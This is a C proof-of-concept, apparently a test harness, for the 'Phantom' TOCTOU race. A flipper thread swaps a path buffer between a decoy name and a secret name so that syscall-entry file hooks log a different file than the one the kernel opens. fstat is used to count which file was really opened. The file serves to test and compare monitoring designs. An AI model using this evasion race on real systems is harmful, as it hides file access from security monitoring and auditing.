// phantom_open.c: Phantom-style TOCTOU against syscall-entry file hooks (DEF CON 29).
// A second thread flips the path buffer between two names while the main thread opens
// it in a loop. A hook that copies the path from user memory at sys_enter can record a
// different file than the one the kernel then opens; a hook that looks at the opened
// struct file (sys_exit fd -> file, BPF LSM file_open, fanotify) cannot be fooled.
// The flip is one aligned 8-byte store, so the buffer always holds one of the two names.
// Usage (run inside a private directory holding both files): phantom_open <iterations>
#define _GNU_SOURCE
#include <fcntl.h>
#include <pthread.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

// The path, as text and as three 8-byte words. The first word is "phantom-", the second is
// "decoy000" or "SECRET00", the third is the zeros that end the string. DECOY and SECRET are
// the two values of the second word.
static union { char s[24]; uint64_t w[3]; } path __attribute__((aligned(8))) = { .s = "phantom-decoy000" };
static uint64_t DECOY, SECRET;
static atomic_int stop;

// flipper rewrites the second word for as long as the test runs. volatile keeps the compiler
// from dropping one of the two stores.
static void *flipper(void *arg) {
    (void)arg;
    volatile uint64_t *w = &path.w[1];
    while (!atomic_load_explicit(&stop, memory_order_relaxed)) { *w = SECRET; *w = DECOY; }
    return NULL;
}

int main(int argc, char **argv) {
    long n = argc > 1 ? atol(argv[1]) : 200000;
    struct stat sd, ss, st;
    // The two words, and the inode numbers of the two files, by which an open is told afterwards.
    memcpy(&DECOY, "decoy000", 8);
    memcpy(&SECRET, "SECRET00", 8);
    if (stat("phantom-decoy000", &sd) || stat("phantom-SECRET00", &ss)) { perror("stat (run in the directory holding both files)"); return 2; }
    pthread_t t;
    pthread_create(&t, NULL, flipper, NULL);
    long secret = 0, decoy = 0, failed = 0;
    // The opens. The kernel reads the name once and opens that file. fstat on the descriptor says
    // which of the two it was.
    for (long i = 0; i < n; i++) {
        int fd = open(path.s, O_RDONLY | O_CLOEXEC);
        if (fd < 0) { failed++; continue; }
        if (fstat(fd, &st) == 0) {            // ground truth: which inode did the kernel open?
            if (st.st_ino == ss.st_ino) secret++;
            else if (st.st_ino == sd.st_ino) decoy++;
        }
        close(fd);
    }
    atomic_store(&stop, 1);
    pthread_join(t, NULL);
    printf("truth opens: phantom-SECRET00=%ld phantom-decoy000=%ld failed=%ld\n", secret, decoy, failed);
    return 0;
}
